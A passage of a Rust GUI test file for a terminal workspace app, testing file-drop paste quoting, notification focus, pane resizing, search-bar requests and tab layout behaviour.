    cx.simulate_event(gpui::FileDropEvent::Entered {
        position: at(2., 1.),
        paths,
    });
    assert!(!cx.update(|window, _| window.last_input_was_keyboard()));
    // 끄는 중 키를 눌러도 다음 Pending/Submit이 다시 마우스 모달리티로 전환한다.
    cx.simulate_keystrokes("cmd-c");
    assert!(cx.update(|window, _| window.last_input_was_keyboard()));
    cx.simulate_event(gpui::FileDropEvent::Pending {
        position: at(2., 1.),
    });
    assert!(!cx.update(|window, _| window.last_input_was_keyboard()));
    cx.simulate_keystrokes("cmd-c");
    assert!(cx.update(|window, _| window.last_input_was_keyboard()));
    cx.simulate_event(gpui::FileDropEvent::Submit {
        position: at(2., 1.),
    });
    assert!(!cx.update(|window, _| window.last_input_was_keyboard()));
    cx.run_until_parked();
    assert_eq!(input(), b"\x1b[200~'/tmp/a b' '/tmp/it'\\''s' \x1b[201~");

    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let f = Clipboard {
                text: "원격 복사".to_owned(),
            }
            .encode()
            .unwrap();
            frame(s, &f, cx);
        });
    });
    assert_eq!(clip(cx).as_deref(), Some("원격 복사"));
}

/// MK-044: 입력 대기 알림 클릭 시 해당 세션의 탭·분할 칸으로 이동하고 알림이 닫힌다.
#[gpui::test]
fn notification_click_focuses_pane_across_tabs_and_splits(cx: &mut TestAppContext) {
    #[derive(Clone)]
    struct Dynamic(Arc<std::sync::Mutex<sidebar::Snapshot>>);
    impl sidebar::Source for Dynamic {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.lock().unwrap().clone())
        }
    }

    let source = Dynamic(Arc::new(std::sync::Mutex::new(sidebar::Snapshot {
        sessions: vec![
            sidebar::Session {
                id: krill_proto::SessionId(11),
                status: krill_proto::control::AgentStatus {
                    state: krill_proto::control::AgentState::Working,
                    agent: "claude".into(),
                    since_unix_ns: 1,
                    ..krill_proto::control::AgentStatus::UNKNOWN
                },
                worktree: Some("/repo/wt-a".into()),
                cwd: Some("/repo/wt-a".into()),
                account: None,
            },
            sidebar::Session {
                id: krill_proto::SessionId(22),
                status: krill_proto::control::AgentStatus {
                    state: krill_proto::control::AgentState::Working,
                    agent: "codex".into(),
                    since_unix_ns: 1,
                    ..krill_proto::control::AgentStatus::UNKNOWN
                },
                worktree: Some("/repo/wt-b".into()),
                cwd: Some("/repo/wt-b".into()),
                account: None,
            },
        ],
        trees: [(
            "/repo".into(),
            vec!["/repo/wt-a".into(), "/repo/wt-b".into()],
        )]
        .into(),
    })));

    let (view, vcx) = open(cx, state_path("alert-focus"));
    // 탭 0: 왼쪽 칸(pane_a = 세션 11) + 오른쪽 분할 칸(pane_b = 세션 22), 그 뒤 새 탭(탭 1)으로 이동.
    vcx.simulate_keystrokes("cmd-d");
    let (pane_a, pane_b) = vcx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let visible = s.layout.visible();
            let (a, b) = (visible[0], visible[1]);
            s.change(true, cx, |l| {
                l.set_session(a, krill_proto::SessionId(11));
                l.set_session(b, krill_proto::SessionId(22));
            });
            s.sidebar
                .update(cx, |sb, cx| sb.connect_source(Arc::new(source.clone()), cx));
            (a, b)
        })
    });
    vcx.simulate_keystrokes("cmd-t");
    vcx.run_until_parked();
    assert_eq!(layout_of(&view, vcx).active(), 1);
    assert_ne!(layout_of(&view, vcx).active_tab().focused, pane_a);
    assert_ne!(layout_of(&view, vcx).active_tab().focused, pane_b);

    // 500ms(< 5초) 안에 세션 11이 Waiting으로 전환되면 "pane:11" 알림이 뜬다.
    source.0.lock().unwrap().sessions[0].status = krill_proto::control::AgentStatus {
        state: krill_proto::control::AgentState::Waiting,
        agent: "claude".into(),
        since_unix_ns: 2,
        ..krill_proto::control::AgentStatus::UNKNOWN
    };
    vcx.executor().advance_clock(Duration::from_millis(500));
    vcx.run_until_parked();

    let notif = vcx
        .delivered_system_notifications()
        .into_iter()
        .find(|n| n.tag.as_ref() == "pane:11")
        .expect("pane:11 notification should be shown within 500ms");

    // 알림을 클릭하면 탭 0의 pane_a(세션 11)로 포커스가 이동하고 알림이 닫힌다.
    vcx.simulate_system_notification_response(gpui::SystemNotificationResponse {
        tag: notif.tag,
        action_id: None,
    });
    vcx.run_until_parked();
    let l = layout_of(&view, vcx);
    assert_eq!(l.active(), 0);
    assert_eq!(l.active_tab().focused, pane_a);
    assert_eq!(
        l.session(l.active_tab().focused),
        Some(krill_proto::SessionId(11))
    );
    assert!(
        !vcx.delivered_system_notifications()
            .iter()
            .any(|n| n.tag.as_ref() == "pane:11")
    );

    // 정리: Working 세션을 비워 잠자기 방지 assertion을 해제한다.
    source.0.lock().unwrap().sessions.clear();
    vcx.executor().advance_clock(Duration::from_millis(500));
    vcx.run_until_parked();
}

/// OWE-534: 칸 크기를 재서 붙은 연결로 `Resize`·`Focus`를 보내고, 칸을 나누면 줄어든 폭을 다시 보낸다.
#[gpui::test]
fn pane_size_reaches_session_and_follows_split(cx: &mut TestAppContext) {
    use std::os::unix::net::UnixStream;

    use krill_proto::roles;
    use krill_proto::screen::Msg as _;

    let (view, cx) = open(cx, state_path("fit"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(std::time::Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let mut l = Live::new(Task::ready(()));
            l.pane.link(
                krill_proto::SessionId(3),
                1,
                pane::Writer::spawn(ours).unwrap(),
                krill_proto::input::FEAT_INPUT | roles::FEAT_ROLES,
                Now::get(),
            );
            s.live.insert(pane, l);
            cx.notify();
        });
    });
    cx.run_until_parked();
    cx.executor().advance_clock(Duration::from_millis(75));
    cx.run_until_parked();
    let mut next = || {
        let (k, b) = krill_proto::ipc::read_frame(&mut theirs).unwrap().unwrap();
        roles::Request::decode(k, &b).unwrap()
    };
    let roles::Request::Resize { cols, rows } = next() else {
        panic!("resize first");
    };
    assert_eq!(next(), roles::Request::Focus);
    let grid = cx.update(|_, cx| view.read(cx).live[&pane].pane.grid());
    assert_eq!(grid, Some((cols, rows)));
    assert!(cols > 10 && rows > 5, "{cols}x{rows}");
    let (viewport, (bounds, cell)) = cx.update(|window, cx| {
        (
            window.viewport_size(),
            view.read(cx).live[&pane].painted.get(),
        )
    });
    assert!(
        bounds.origin.y + cell.height * f32::from(rows)
            <= viewport.height
                - krill_app_core::ui::STATUS_BAR_HEIGHT
                - krill_app_core::ui::SPACE_2,
        "terminal bottom must not clip into bottom padding or status bar"
    );

    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    cx.executor().advance_clock(Duration::from_millis(75));
    cx.run_until_parked();
    let roles::Request::Resize {
        cols: half,
        rows: same,
    } = next()
    else {
        panic!("resize after split");
    };
    assert_eq!(next(), roles::Request::Focus);
    // OWE-653: 단일 칸은 패인 헤더가 없고 분할하면 헤더 줄이 생겨 행이 그만큼 줄 수 있다.
    assert!(
        half < cols && same <= rows && same + 2 >= rows,
        "{cols}x{rows} -> {half}x{same}"
    );
}

/// AS-01: `fit_probe` 측정 요소(`canvas().absolute().size_full()`)가 재는 영역을 실측한다.
/// `render_pane`과 같은 구조(패딩 8 몸통 > `size_full().relative()` 안쪽 > 절대 측정 요소).
/// 내용 박스(384×284)를 재면 정상, 패딩 박스(400×300)를 재면 PTY가 1~2열·1행 과대다.
struct ProbeBounds {
    seen: std::rc::Rc<std::cell::RefCell<Option<gpui::Bounds<gpui::Pixels>>>>,
}
impl gpui::Render for ProbeBounds {
    fn render(
        &mut self,
        _window: &mut gpui::Window,
        _cx: &mut gpui::Context<Self>,
    ) -> impl gpui::IntoElement {
        let seen = self.seen.clone();
        gpui::div()
            .size(gpui::px(400.))
            .h(gpui::px(300.))
            .p(gpui::px(8.))
            .child(
                gpui::div().size_full().relative().child(
                    gpui::canvas(
                        move |bounds, _, _| {
                            seen.replace(Some(bounds));
                        },
                        |_, (), _, _| {},
                    )
                    .absolute()
                    .size_full(),
                ),
            )
    }
}
// `canvas` paint 클로저의 2번째 인자는 `()`다(`fit.rs`의 측정 요소와 같은 모양).
#[gpui::test]
fn probe_measures_content_box_of_padded_pane(cx: &mut TestAppContext) {
    let seen: std::rc::Rc<std::cell::RefCell<Option<gpui::Bounds<gpui::Pixels>>>> =
        std::rc::Rc::default();
    let seen_probe = seen.clone();
    let (_view, cx) = cx.add_window_view(|_, _| ProbeBounds { seen: seen_probe });
    cx.run_until_parked();
    let bounds = seen.borrow().expect("probe painted");
    assert_eq!(
        (bounds.size.width, bounds.size.height),
        (gpui::px(384.), gpui::px(284.)),
        "probe must measure the content box, not the padding box"
    );
}

/// OWE-575: 타이틀바의 좌우 패널 토글 버튼·단축키가 사이드바와 오른쪽 패널을 접고 펴며, 하단 상태 바가 렌더링된다.
#[gpui::test]
fn titlebar_collapse_toggles_and_status_bar(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("chrome"));
    cx.run_until_parked();

    assert!(cx.debug_bounds("sidebar-column").is_some());
    assert!(cx.debug_bounds("panel-column").is_some());
    assert!(cx.debug_bounds("status-bar").is_some());
    assert!(cx.debug_bounds("status-daemon").is_some());
    assert!(cx.debug_bounds("status-usage").is_some());
    assert!(cx.update(|_, cx| view.read(cx).diff.read(cx).is_visible()));

    let sidebar_btn = cx.debug_bounds("toggle-sidebar").unwrap();
    cx.simulate_mouse_down(
        sidebar_btn.center(),
        MouseButton::Left,
        Modifiers::default(),
    );
    cx.simulate_mouse_up(
        sidebar_btn.center(),
        MouseButton::Left,
        Modifiers::default(),
    );
    cx.run_until_parked();
    assert!(cx.debug_bounds("sidebar-column").is_none());

    cx.simulate_keystrokes("cmd-b");
    cx.run_until_parked();
    assert!(cx.debug_bounds("sidebar-column").is_some());

    assert!(cx.debug_bounds("split-right").is_none());
    let panel_btn = cx.debug_bounds("toggle-panel").unwrap();
    cx.simulate_mouse_down(panel_btn.center(), MouseButton::Left, Modifiers::default());
    cx.simulate_mouse_up(panel_btn.center(), MouseButton::Left, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("panel-column").is_none());
    assert!(!cx.update(|_, cx| view.read(cx).diff.read(cx).is_visible()));

    let panel_btn = cx.debug_bounds("toggle-panel").unwrap();
    cx.simulate_mouse_down(panel_btn.center(), MouseButton::Left, Modifiers::default());
    cx.simulate_mouse_up(panel_btn.center(), MouseButton::Left, Modifiers::default());
    cx.run_until_parked();
    assert!(cx.debug_bounds("panel-column").is_some());
    assert!(cx.update(|_, cx| view.read(cx).diff.read(cx).is_visible()));

    pick_overflow(cx, "down down down enter");
    assert!(cx.debug_bounds("panel-column").is_none());
    assert!(!cx.update(|_, cx| view.read(cx).diff.read(cx).is_visible()));

    cx.simulate_keystrokes("cmd-alt-b");
    cx.run_until_parked();
    assert!(cx.debug_bounds("panel-column").is_some());
    assert!(cx.update(|_, cx| view.read(cx).diff.read(cx).is_visible()));

    let inner_collapse = cx.debug_bounds("diff-collapse").unwrap();
    cx.simulate_mouse_down(
        inner_collapse.center(),
        MouseButton::Left,
        Modifiers::default(),
    );
    cx.simulate_mouse_up(
        inner_collapse.center(),
        MouseButton::Left,
        Modifiers::default(),
    );
    cx.run_until_parked();
    assert!(cx.debug_bounds("panel-column").is_none());
    assert!(!cx.update(|_, cx| view.read(cx).diff.read(cx).is_visible()));
}

/// 종료된 라이브 세션은 칸을 정리하고, 보존된 콜드 화면은 Restart로 새 세션을 시작한다.
#[gpui::test]
fn closed_pane_is_removed_and_cold_pane_can_restart(cx: &mut TestAppContext) {
    use krill_proto::control::Cold;
    use krill_proto::screen::{Closed, Msg as _, Op, Seq};

    let (view, cx) = open(cx, state_path("restart-chip"));
    let pane = layout_of(&view, cx).active_tab().focused;
    assert_eq!(pane.get(), 0);
    let (ours, _theirs) = UnixStream::pair().unwrap();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.layout.set_session(pane, krill_proto::SessionId(11));
            s.attach_test(pane, krill_proto::SessionId(11), ours, cx);
        });
    });
    cx.run_until_parked();
    assert!(cx.debug_bounds("restart-0").is_none());

    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let closed = Closed { seq: Seq(1) }.encode().unwrap();
            let (k, b) = ipc::read_frame(&mut &closed[..]).unwrap().unwrap();
            assert!(!s.on_frame(pane, k, &b, cx));
        });
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(!s.layout.pane_exists(pane));
        assert!(s.workspace_closing.contains(&(
            krill_app_core::hosts::HostId::Local,
            krill_proto::SessionId(11)
        )));
    });
    assert!(cx.debug_bounds("restart-0").is_none());
    let pane = view.update(cx, |s, cx| {
        s.change(true, cx, Layout::new_tab);
        s.layout.active_tab().focused
    });

    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.layout.set_session(pane, krill_proto::SessionId(12));
            s.live.insert(pane, Live::new(Task::ready(())));
            s.cold(
                pane,
                krill_proto::SessionId(12),
                Cold {
                    screen: vec![Op::Reset { cols: 10, lines: 2 }],
                    history: Vec::new(),
                },
                cx,
            );
        });
    });
    cx.run_until_parked();
    assert_eq!(pane.get(), 1);
    let chip = cx
        .debug_bounds("restart-1")
        .expect("cold pane shows restart chip");
    cx.simulate_mouse_down(chip.center(), MouseButton::Left, Modifiers::default());
    cx.simulate_mouse_up(chip.center(), MouseButton::Left, Modifiers::default());
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).session(pane), None);
}

/// MK-059(OWE-584): ⌘F로 검색 바를 열어 검색어 입력·이전/다음 이동 시 SEARCH 요청을 보내고,
/// `SEARCH_RESULT` 응답으로 일치 칸 하이라이트·상태 문구를 갱신하며 Esc로 닫는다.
#[gpui::test]
fn cmd_f_search_bar_requests_and_highlights(cx: &mut TestAppContext) {
    use krill_app_core::terminal::Highlight;
    use krill_proto::screen::{Cell, Msg as _, Op, Revision, Seq, encode_update};
    use krill_proto::search::{
        Cursor, Direction, Hit, SearchRequest, SearchResult, Snapshot, Source as SearchSource,
    };

    let (view, cx) = open(cx, state_path("search"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    let row = |t: &str| {
        t.chars()
            .map(|ch| Cell {
                ch,
                ..Cell::default()
            })
            .collect()
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(7), ours, cx);
            let ops = vec![
                Op::Reset { cols: 20, lines: 2 },
                Op::Line {
                    line: 0,
                    cells: row("first line"),
                },
                Op::Line {
                    line: 1,
                    cells: row("second match"),
                },
            ];
            let f = &encode_update(Revision(1), Seq(1), ops).unwrap()[0];
            let (k, b) = ipc::read_frame(&mut &f[..]).unwrap().unwrap();
            assert!(s.on_frame(pane, k, &b, cx));
        });
    });
    cx.run_until_parked();

    cx.simulate_keystrokes("cmd-f");
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).search.is_some()));
    cx.simulate_input("match");
    cx.run_until_parked();
    theirs.set_nonblocking(true).unwrap();
    assert!(ipc::read_frame(&mut theirs).is_err());
    cx.executor().advance_clock(Duration::from_millis(149));
    cx.run_until_parked();
    assert!(ipc::read_frame(&mut theirs).is_err());
    cx.executor().advance_clock(Duration::from_millis(1));
    cx.run_until_parked();
    // pane-writer runs on an OS thread; parking the UI executor does not flush its queue.
    // Keep the no-send checks nonblocking, then use the existing read timeout for delivery.
    theirs.set_nonblocking(false).unwrap();
    let (k, b) = ipc::read_frame(&mut theirs).unwrap().unwrap();
    let req1 = SearchRequest::decode(k, &b).unwrap();
    theirs.set_nonblocking(true).unwrap();
    assert!(
        ipc::read_frame(&mut theirs).is_err(),
        "one debounced request"
    );
    theirs.set_nonblocking(false).unwrap();
    assert_eq!(req1.query, "match");
    assert_eq!(req1.direction, Direction::Next);
    assert_eq!(req1.after, None);

    // SEARCH_RESULT 응답을 보내면 하이라이트와 검색 바 상태("2/3")가 반영된다.
    let snap = Snapshot {
        revision: Revision(1),
        seq: Seq(1),
        oldest: Seq(0),
        pages: 0,
    };
    let res = SearchResult {
        req: req1.req,
        snapshot: snap,
        total: 3,
        hit: Some(Hit {
            index: 1,
            source: SearchSource::Screen,
            row: 1,
            total_rows: 2,
            column: 7,
            cols: 5,
            cells: row("second match"),
        }),
        wrapped: false,
        stale: false,
        incomplete: false,
        approximate: false,
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let f = res.encode().unwrap();
            let (k, b) = ipc::read_frame(&mut &f[..]).unwrap().unwrap();
            assert!(s.on_frame(pane, k, &b, cx));
        });
    });
    cx.run_until_parked();
    assert_eq!(
        cx.update(|_, cx| view.read(cx).live[&pane].pane.highlight()),
        Some(Highlight {
            line: 1,
            column: 7,
            cols: 5,
        })
    );
    assert_eq!(
        cx.update(|_, cx| {
            view.read(cx)
                .search
                .as_ref()
                .map(|(b, _)| b.read(cx).status().to_owned())
        }),
        Some("2/3".to_owned())
    );

    // ↑(이전) 키를 누르면 Cursor가 담긴 Previous 요청이 나간다.
    cx.simulate_keystrokes("up");
    cx.run_until_parked();
    let (k, b) = ipc::read_frame(&mut theirs).unwrap().unwrap();
    let req2 = SearchRequest::decode(k, &b).unwrap();
    assert_eq!(req2.direction, Direction::Previous);
    assert_eq!(
        req2.after,
        Some(Cursor {
            snapshot: snap,
            index: 1,
        })
    );

    // Esc로 닫으면 검색 바와 하이라이트가 사라진다.
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).search.is_none()));
    assert_eq!(
        cx.update(|_, cx| view.read(cx).live[&pane].pane.highlight()),
        None
    );
}

/// OWE-868: ⌘G/⇧⌘G로 다음/이전 일치를 찾고, 화면 안의 모든 일치 범위를 모으며,
/// 에디터 파일 탭에서는 ⌘F로 터미널 검색 바를 열지 않는다.
#[gpui::test]
fn cmd_g_steps_and_cmd_f_ignores_editor_tab(cx: &mut TestAppContext) {
    use krill_app_core::terminal::Highlight;
    use krill_proto::screen::{Cell, Msg as _, Op, Revision, Seq, encode_update};
    use krill_proto::search::{
        Cursor, Direction, Hit, SearchRequest, SearchResult, Snapshot, Source as SearchSource,
    };

    let (view, cx) = open(cx, state_path("search-step"));
    let (ours, mut theirs) = UnixStream::pair().unwrap();
    theirs
        .set_read_timeout(Some(Duration::from_secs(2)))
        .unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    let row = |t: &str| {
        t.chars()
            .map(|ch| Cell {
                ch,
                ..Cell::default()
            })
            .collect()
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(7), ours, cx);
            let ops = vec![
                Op::Reset { cols: 20, lines: 2 },
                Op::Line {
                    line: 0,
                    cells: row("first line"),
                },
                Op::Line {
                    line: 1,
                    cells: row("second match"),
                },
            ];
            let f = &encode_update(Revision(1), Seq(1), ops).unwrap()[0];
            let (k, b) = ipc::read_frame(&mut &f[..]).unwrap().unwrap();
            assert!(s.on_frame(pane, k, &b, cx));
        });
    });
    cx.run_until_parked();

    cx.simulate_keystrokes("cmd-f");
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).search.is_some()));
    cx.simulate_input("match");
    cx.run_until_parked();
    cx.executor().advance_clock(Duration::from_millis(150));
    cx.run_until_parked();
    let mut requests = Vec::new();
    while let Ok(Some((k, b))) = ipc::read_frame(&mut theirs) {
        requests.push(SearchRequest::decode(k, &b).unwrap());
    }
    assert_eq!(requests.len(), 1);
    let snap = Snapshot {
        revision: Revision(1),
        seq: Seq(1),
        oldest: Seq(0),
        pages: 0,
    };
    let res = SearchResult {
        req: requests[0].req,
        snapshot: snap,
        total: 3,
        hit: Some(Hit {
            index: 1,
            source: SearchSource::Screen,
            row: 1,
            total_rows: 2,
            column: 7,
            cols: 5,
            cells: row("second match"),
        }),
        wrapped: false,
        stale: false,
        incomplete: false,
        approximate: false,
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            let f = res.encode().unwrap();
            let (k, b) = ipc::read_frame(&mut &f[..]).unwrap().unwrap();
            assert!(s.on_frame(pane, k, &b, cx));
        });
    });
    cx.run_until_parked();
    assert_eq!(
        cx.update(|_, cx| view.read(cx).live[&pane].pane.highlight()),
        Some(Highlight {
            line: 1,
            column: 7,
            cols: 5,
        })
    );
    // 화면 안의 모든 일치 범위도 모은다.
    assert_eq!(
        cx.update(|_, cx| view.read(cx).live[&pane].pane.highlights().to_vec()),
        vec![Highlight {
            line: 1,
            column: 7,
            cols: 5,
        }]
    );

    // ⌘G(다음)는 Cursor를 실어 Next 요청을 보낸다.
    cx.simulate_keystrokes("cmd-g");
    cx.run_until_parked();
    let (k, b) = ipc::read_frame(&mut theirs).unwrap().unwrap();
    let next = SearchRequest::decode(k, &b).unwrap();
    assert_eq!(next.direction, Direction::Next);
    assert_eq!(
        next.after,
        Some(Cursor {
            snapshot: snap,
            index: 1,
        })
    );

    // ⇧⌘G(이전)는 Cursor를 실어 Previous 요청을 보낸다.
    cx.simulate_keystrokes("cmd-shift-g");
    cx.run_until_parked();
    let (k, b) = ipc::read_frame(&mut theirs).unwrap().unwrap();
    let prev = SearchRequest::decode(k, &b).unwrap();
    assert_eq!(prev.direction, Direction::Previous);
    assert_eq!(
        prev.after,
        Some(Cursor {
            snapshot: snap,
            index: 1,
        })
    );

    // Esc로 바를 닫고 에디터 파일 탭으로 가면 ⌘F가 바를 열지 않는다.
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).search.is_none()));
    let tmp = std::env::temp_dir().join(format!("krill-owe-868-{}.rs", std::process::id()));
    std::fs::write(&tmp, "fn main() {}\n").expect("write temp file");
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.open_file(tmp.clone(), cx);
        });
    });
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-f");
    cx.run_until_parked();
    assert!(cx.update(|_, cx| view.read(cx).search.is_none()));
    std::fs::remove_file(&tmp).ok();
}

/// 설 실기(v0.1.12): 탭이 많을 때 ⌘숫자·새 탭처럼 클릭 없이 바뀐 활성 탭이 넘침 영역에 가려졌다.
/// 활성 탭은 언제나 탭 줄 안(오른쪽 명령 버튼들 왼쪽)에 보여야 한다.
#[gpui::test]
fn active_tab_stays_visible_after_keyboard_switch(cx: &mut TestAppContext) {
    cx.update(|cx| cx.set_reduce_motion(true));
    let (view, cx) = open(cx, state_path("tab-reveal"));
    for _ in 0..14 {
        cx.simulate_keystrokes("cmd-t");
        cx.run_until_parked();
    }
    let visible = |cx: &mut gpui::VisualTestContext, view: &gpui::Entity<Shell>| {
        let active = layout_of(view, cx).active();
        // 탭 위치는 앞 프레임 레이아웃에서 오므로 몇 프레임을 실제로 그린다.
        for _ in 0..60 {
            cx.executor()
                .advance_clock(std::time::Duration::from_millis(16));
            cx.update(gpui::Window::simulate_next_frame);
            cx.run_until_parked();
            cx.update(|window, cx| window.draw(cx).clear(cx));
        }
        let tab = cx
            .debug_bounds(Box::leak(format!("session-tab-{active}").into_boxed_str()))
            .unwrap();
        let limit = cx.debug_bounds("new-tab").unwrap();
        (
            active,
            tab.right() <= limit.left() && tab.left() >= gpui::px(0.),
        )
    };
    let (active, ok) = visible(cx, &view);
    assert!(ok, "new last tab {active} must be visible");
    cx.simulate_keystrokes("ctrl-1");
    cx.run_until_parked();
    let (active, ok) = visible(cx, &view);
    assert_eq!(active, 0);
    assert!(ok, "first tab must scroll back into view");
}

/// 설 실화면 QA(v0.1.17): 탭 최소 폭이 생긴 뒤 1200px 창에서 사이드바로 연 넷째 탭이 줄 밖에 숨었다.
/// 애니메이션을 켠 채(실사용 기본값) 새 마지막 탭이 보이는지 확인한다.
#[gpui::test]
fn new_last_tab_is_revealed_with_motion_in_narrow_window(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("tab-reveal-motion"));
    cx.simulate_resize(gpui::size(px(1200.), px(761.)));
    for n in 0..4 {
        cx.simulate_keystrokes("cmd-t");
        cx.run_until_parked();
        for _ in 0..60 {
            cx.executor()
                .advance_clock(std::time::Duration::from_millis(16));
            cx.update(gpui::Window::simulate_next_frame);
            cx.run_until_parked();
            cx.update(|window, cx| window.draw(cx).clear(cx));
        }
        let active = layout_of(&view, cx).active();
        let tab = cx
            .debug_bounds(Box::leak(format!("session-tab-{active}").into_boxed_str()))
            .unwrap();
        let limit = cx.debug_bounds("new-tab").unwrap();
        let all: Vec<_> = (0..=active)
            .map(|i| {
                cx.debug_bounds(Box::leak(format!("session-tab-{i}").into_boxed_str()))
                    .map(|b| (b.left(), b.right()))
            })
            .collect();
        let drag = cx
            .debug_bounds("titlebar-drag")
            .map(|b| (b.left(), b.right()));
        // 넘침 메뉴(⌄) 버튼에 가려도 안 된다(설 실화면: 닫기 ×가 ⌄ 밑에 숨음).
        let menu = cx
            .debug_bounds("tab-overflow-menu")
            .map_or(limit.left(), |b| b.left());
        assert!(
            tab.right() <= limit.left() && tab.right() <= menu,
            "tab {n}: active {active} {tab:?} hidden behind {limit:?} menu={menu:?}; all={all:?} drag={drag:?}"
        );
    }
    // 다른 탭으로 갔다가 마지막 탭으로 돌아와도(복원처럼 이미 있는 탭) ⌄ 밑에 가리지 않는다.
    for keys in ["ctrl-1", "ctrl-4"] {
        cx.simulate_keystrokes(keys);
        cx.run_until_parked();
        for _ in 0..60 {
            cx.executor()
                .advance_clock(std::time::Duration::from_millis(16));
            cx.update(gpui::Window::simulate_next_frame);
            cx.run_until_parked();
            cx.update(|window, cx| window.draw(cx).clear(cx));
        }
    }
    let active = layout_of(&view, cx).active();
    assert_eq!(active, 3);
    let tab = cx.debug_bounds("session-tab-3").unwrap();
    let menu = cx.debug_bounds("tab-overflow-menu").unwrap();
    assert!(
        tab.right() <= menu.left(),
        "switch back: {tab:?} under menu {menu:?}"
    );
    // 표시가 끝난 뒤 앞 탭 제목이 길어져(복원 직후 데몬이 제목을 줌) 활성 탭이 밀려나도 다시 보이게 한다.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.layout
                .set_tab_title(1, Some("a-much-longer-restored-title"));
            s.layout
                .set_tab_title(2, Some("another-long-restored-title"));
            cx.notify();
        });
    });
    for _ in 0..60 {
        cx.executor()
            .advance_clock(std::time::Duration::from_millis(16));
        cx.update(gpui::Window::simulate_next_frame);
        cx.run_until_parked();
        cx.update(|window, cx| window.draw(cx).clear(cx));
    }
    let tab = cx.debug_bounds("session-tab-3").unwrap();
    let menu = cx.debug_bounds("tab-overflow-menu").unwrap();
    assert!(
        tab.right() <= menu.left(),
        "late titles: {tab:?} under menu {menu:?}"
    );
}

#[gpui::test]
fn tabs_middle_close_and_drag_keep_session_identity(cx: &mut TestAppContext) {
    let path = state_path("tab-pointer");
    let (view, cx) = open(cx, path.clone());
    cx.simulate_keystrokes("cmd-t cmd-t");
    cx.run_until_parked();
    let before = layout_of(&view, cx);
    let first = cx.debug_bounds("session-tab-0").unwrap();
    let last = cx.debug_bounds("session-tab-2").unwrap();
    drag(cx, first.center(), last.center());
    let after = layout_of(&view, cx);
    assert_eq!(after.tabs()[2], before.tabs()[0]);
    assert_eq!(after.active_tab(), before.active_tab());
    assert_eq!(Layout::load(&path).unwrap(), after);

    let tab = cx.debug_bounds("session-tab-0").unwrap();
    cx.simulate_mouse_down(tab.center(), MouseButton::Middle, Modifiers::default());
    cx.simulate_mouse_up(tab.center(), MouseButton::Middle, Modifiers::default());
    cx.run_until_parked();
    let closed = layout_of(&view, cx);
    assert_eq!(closed.tabs().len(), 2);
    assert_eq!(closed.active_tab(), after.active_tab());
    assert_eq!(Layout::load(&path).unwrap(), closed);
}

/// v0.1.17: 상단 탭은 안쪽 여백·최소 폭·탭 사이 구분선이 있어 탭 경계가 보인다(STYLEGUIDE §5.3 탭 규칙).
/// 1200px 창에 탭 6개여도 타이틀바 오른쪽 버튼은 탭 줄 밖에 남는다(넘치는 탭은 스크롤).
#[gpui::test]
fn tabs_have_padding_min_width_and_separators(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("tab-metrics"));
    cx.simulate_resize(gpui::size(px(1200.), px(800.)));
    for _ in 0..5 {
        cx.simulate_keystrokes("cmd-t");
        cx.run_until_parked();
    }
    cx.simulate_keystrokes("ctrl-1");
    cx.run_until_parked();
    cx.update(|window, cx| window.draw(cx).clear(cx));
    assert_eq!(layout_of(&view, cx).tabs().len(), 6);
    assert_eq!(layout_of(&view, cx).active(), 0);
    let tab = cx.debug_bounds("session-tab-1").expect("tab 1");
    let prefix = cx.debug_bounds("tab-prefix-1").expect("tab 1 prefix");
    // 비활성 탭의 닫기 버튼은 호버 때만 그려지므로 늘 보이는 활성 탭(0)에서 잰다.
    let active_tab = cx.debug_bounds("session-tab-0").expect("tab 0");
    let close = cx.debug_bounds("close-tab-0").expect("tab 0 close");
    assert!(
        prefix.left() - tab.left() >= krill_app_core::ui::SPACE_3,
        "left padding tab={tab:?} prefix={prefix:?}"
    );
    assert!(
        tab.size.width >= krill_app_core::ui::TAB_MIN_WIDTH
            && tab.size.width <= krill_app_core::ui::TAB_MAX_WIDTH,
        "tab width {:?}",
        tab.size.width
    );
    assert!(
        active_tab.right() - close.right() <= px(8.),
        "close button sits at the right edge tab={active_tab:?} close={close:?}"
    );
    // 비활성 탭 1의 오른쪽 구분선은 탭 오른쪽 끝에 붙는다. 활성 탭(0)이 그 경계를 맡는 탭 0 쪽은 같은 자리를 지킨다.
    let sep = cx.debug_bounds("tab-separator-1").expect("separator 1");
    assert!(
        tab.right() - sep.right() <= px(2.),
        "separator {sep:?} tab {tab:?}"
    );
    let next = cx.debug_bounds("session-tab-2").expect("tab 2");
